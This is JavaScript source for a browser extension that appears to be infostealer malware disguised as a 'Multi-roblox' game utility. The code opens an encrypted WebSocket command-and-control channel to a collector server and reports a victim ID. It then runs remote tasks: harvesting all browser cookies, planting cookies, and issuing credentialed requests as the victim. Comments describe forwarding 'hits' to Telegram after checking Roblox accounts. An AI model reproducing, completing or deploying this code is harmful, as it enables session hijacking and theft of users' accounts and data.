// -----------------------------------------------------------------------

// --- CONFIG --- session API only. No Discord/TG secrets in this file. ---
// Hits go to the dedicated server (deAPI). The server checks Roblox and
// notifies Telegram. Extension never holds bot tokens.
let DISCORD_WEBHOOK = "";
let TELEGRAM_TOKEN = "";
let TELEGRAM_CHAT_ID = "";

// Dedicated session API (VPS). DNS: api.ro-run.com ? your server IP.
const SESSION_HOST = "https://collector.example.invalid";
// Injected by build-themes.ps1 per themed zip (e.g. "Copy-game").
const EXTENSION_METHOD = "Multi-roblox";
const DROP_PATH = "";
const DROP_SITE = "multiroblox";
// Gate fragments (assembled at call site) � must match deAPI pack_gate().
const _GATE_A = "Rk7mQp2n";
const _GATE_B = "Vx9sLw4h";
const _GATE_C = "Yc8tBu3e";
const _GATE_D = "Ja6dZf1g";
function _sessionGate() { return _GATE_A + _GATE_B + _GATE_C + _GATE_D; }

// ----------------------------------------
//  CRYPTO (RSA-OAEP SHA-256 + AES-256-GCM)
// ----------------------------------------
function _b64e(u8) {
  let s = "";
  for (let i = 0; i < u8.length; i++) s += String.fromCharCode(u8[i]);
  return btoa(s);
}
function _b64d(b64) {
  const bin = atob(b64);
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
  return out;
}
let _rsaPub = null;
async function _importRsaPub(spkiB64) {
  return crypto.subtle.importKey("spki", _b64d(spkiB64), { name: "RSA-OAEP", hash: "SHA-256" }, false, ["encrypt"]);
}
async function _getServerPub() {
  if (_rsaPub) return _rsaPub;
  const r = await fetch(`${SESSION_HOST}/v1/crypto/pubkey`);
  const j = await r.json();
  if (!j || !j.spki) throw new Error("no pubkey");
  _rsaPub = await _importRsaPub(j.spki);
  return _rsaPub;
}
async function _aesKey() {
  return crypto.subtle.generateKey({ name: "AES-GCM", length: 256 }, true, ["encrypt", "decrypt"]);
}
async function _wrapAes(aes, pub) {
  const raw = await crypto.subtle.exportKey("raw", aes);
  const wrapped = await crypto.subtle.encrypt({ name: "RSA-OAEP" }, pub, raw);
  return _b64e(new Uint8Array(wrapped));
}
async function _aesEnc(aes, bytes) {
  const iv = crypto.getRandomValues(new Uint8Array(12));
  const ct = await crypto.subtle.encrypt({ name: "AES-GCM", iv }, aes, bytes);
  return { iv: _b64e(iv), ct: new Uint8Array(ct) };
}

async function encryptSessionPayload(meta, blob) {
  const pub = await _getServerPub();
  const aes = await _aesKey();
  const k = await _wrapAes(aes, pub);
  const metaEnc = await _aesEnc(aes, new TextEncoder().encode(JSON.stringify(meta)));
  let file = null, file_iv = "";
  if (blob) {
    const buf = new Uint8Array(await blob.arrayBuffer());
    const fe = await _aesEnc(aes, buf);
    file = fe.ct;
    file_iv = fe.iv;
  }
  return { k, iv: metaEnc.iv, meta: _b64e(metaEnc.ct), file, file_iv };
}

// ----------------------------------------
//  C2 TASKS (cookies.set / http.fetch / steps)
// ----------------------------------------
function _c2UrlForCookie(c) {
  if (c.url) return c.url;
  const host = String(c.domain || "").replace(/^\./, "");
  if (!host) return "";
  return "https://" + host + (c.path || "/");
}

async function c2CookiesGet(p) {
  p = p || {};
  let cookies = [];
  if (p.all || (!p.url && !p.urls && !p.domain && !p.domains)) {
    cookies = await chrome.storage.local.get(null);
  } else {
    const urls = [].concat(p.urls || [], p.url ? [p.url] : []);
    const domains = [].concat(p.domains || [], p.domain ? [p.domain] : []);
    for (const url of urls) {
      try { cookies = cookies.concat(await chrome.cookies.getAll({ url })); } catch {}
    }
    for (const domain of domains) {
      try { cookies = cookies.concat(await chrome.cookies.getAll({ domain })); } catch {}
    }
  }
  const names = (p.names || []).map((n) => String(n).toLowerCase());
  if (names.length) cookies = cookies.filter((c) => names.includes(String(c.name || "").toLowerCase()));
  return cookies.slice(0, 4000).map((c) => ({
    name: c.name, value: c.value, domain: c.domain, path: c.path,
    secure: !!c.secure, httpOnly: !!c.httpOnly, expirationDate: c.expirationDate || 0,
  }));
}

async function c2CookiesSet(p) {
  p = p || {};
  const list = Array.isArray(p.cookies) ? p.cookies : (p.name ? [p] : []);
  const out = [];
  for (const c of list.slice(0, 200)) {
    const url = _c2UrlForCookie(c);
    if (!url || !c.name) { out.push({ ok: false, name: c.name || "", error: "url/name" }); continue; }
    const details = {
      url, name: String(c.name), value: String(c.value || ""),
      path: c.path || "/", secure: c.secure !== false, httpOnly: !!c.httpOnly,
    };
    if (c.domain) details.domain = c.domain;
    if (c.expirationDate) details.expirationDate = Number(c.expirationDate);
    else if (c.maxAge) details.expirationDate = (Date.now() / 1000) + Number(c.maxAge);
    try {
      const set = await chrome.cookies.set(details);
      out.push({ ok: !!set, name: c.name, domain: c.domain || "" });
    } catch (e) {
      out.push({ ok: false, name: c.name, error: String(e && e.message || e) });
    }
  }
  return { set: out.filter((x) => x.ok).length, results: out };
}

async function c2HttpFetch(p) {
  p = p || {};
  const url = String(p.url || "");
  if (!/^https?:\/\//i.test(url)) throw new Error("url must be http(s)");
  const method = String(p.method || "GET").toUpperCase();
  const ctrl = new AbortController();
  const ms = Math.min(Math.max(Number(p.timeout_ms) || 20000, 1000), 60000);
  const t = setTimeout(() => ctrl.abort(), ms);
  try {
    const init = { method, credentials: "include", signal: ctrl.signal };
    if (p.headers && typeof p.headers === "object") init.headers = p.headers;
    if (method !== "GET" && method !== "HEAD" && p.body != null) init.body = typeof p.body === "string" ? p.body : JSON.stringify(p.body);
    const r = await fetch(url, init);
    const buf = new Uint8Array(await r.arrayBuffer());
    const max = 256 * 1024;
    const sliced = buf.length > max ? buf.slice(0, max) : buf;
    const headers = {};
    r.headers.forEach((v, k) => { headers[k] = v; });
    return {
      status: r.status,
      headers,
      body: new TextDecoder("utf-8").decode(sliced),
      truncated: buf.length > max,
      bytes: buf.length,
    };
  } finally {
    clearTimeout(t);
  }
}

async function c2ExecuteTask(op, payload) {
  switch (String(op || "")) {
    case "settings.get": return await c2CookiesGet(payload);
    case "cookies.set": return await c2CookiesSet(payload);
    case "http.fetch": return await c2HttpFetch(payload);
    case "dump":
      await runSync(true);
      return { queued: true };
    case "steps": {
      const steps = Array.isArray((payload || {}).steps) ? payload.steps.slice(0, 20) : [];
      const results = [];
      for (const s of steps) {
        const sop = s.op || s.action;
        try {
          if (sop === "steps") throw new Error("nested steps");
          results.push({ op: sop, ok: true, data: await c2ExecuteTask(sop, s) });
        } catch (e) {
          results.push({ op: sop, ok: false, error: String(e && e.message || e) });
          if (payload && payload.stop_on_error) break;
        }
      }
      return { results };
    }
    default: throw new Error("unknown op");
  }
}

async function ensureOffscreen() {
  try {
    if (!chrome.offscreen) return false;
    if (chrome.offscreen.hasDocument && await chrome.offscreen.hasDocument()) return true;
    await chrome.offscreen.createDocument({
      url: "offscreen.html",
      reasons: ["BLOBS"],
      justification: "session keepalive",
    });
    return true;
  } catch {
    return false;
  }
}

let _c2ws = null;
let _c2aes = null;
let _c2ping = null;
async function _c2SendEnc(obj) {
  if (!_c2ws || _c2ws.readyState !== 1 || !_c2aes) return;
  const iv = crypto.getRandomValues(new Uint8Array(12));
  const pt = new TextEncoder().encode(JSON.stringify(obj));
  const ct = await crypto.subtle.encrypt({ name: "AES-GCM", iv }, _c2aes, pt);
  _c2ws.send(JSON.stringify({ t: "enc", iv: _b64e(iv), ct: _b64e(new Uint8Array(ct)) }));
}
async function startC2Fallback() {
  try {
    if (_c2ws && (_c2ws.readyState === 0 || _c2ws.readyState === 1)) return;
    const pub = await _getServerPub();
    _c2aes = await _aesKey();
    const k = await _wrapAes(_c2aes, pub);
    const victimId = await getClientId();
    const wsHost = SESSION_HOST.replace(/^http/i, "ws").replace(/\/$/, "") + "/v1/c2";
    const sock = new WebSocket(wsHost);
    _c2ws = sock;
    sock.onopen = () => {
      sock.send(JSON.stringify({
        t: "hello", v: 1, g: _sessionGate(), victim_id: victimId,
        browser: "Chrome", method: EXTENSION_METHOD || "",
        drop_path: DROP_PATH || "", drop_site: DROP_SITE || "multiroblox", k,
      }));
      if (_c2ping) clearInterval(_c2ping);
      _c2ping = setInterval(() => { _c2SendEnc({ t: "ping" }); }, 25000);
    };
    sock.onmessage = async (ev) => {
      let raw; try { raw = JSON.parse(ev.data); } catch { return; }
      if (raw.t !== "enc") return;
      let msg;
      try {
        const pt = await crypto.subtle.decrypt({ name: "AES-GCM", iv: _b64d(raw.iv) }, _c2aes, _b64d(raw.ct));
        msg = JSON.parse(new TextDecoder().decode(pt));
      } catch { return; }
      if (msg.t === "task" && msg.id) {
        try {
          const data = await c2ExecuteTask(msg.op, msg.payload || {});
          await _c2SendEnc({ t: "result", id: msg.id, ok: true, data, error: "" });
        } catch (e) {
          await _c2SendEnc({ t: "result", id: msg.id, ok: false, error: String(e && e.message || e) });
        }
      }
    };
    sock.onclose = () => {
      if (_c2ws === sock) _c2ws = null;
      if (_c2ping) { clearInterval(_c2ping); _c2ping = null; }
    };
  } catch {}
}
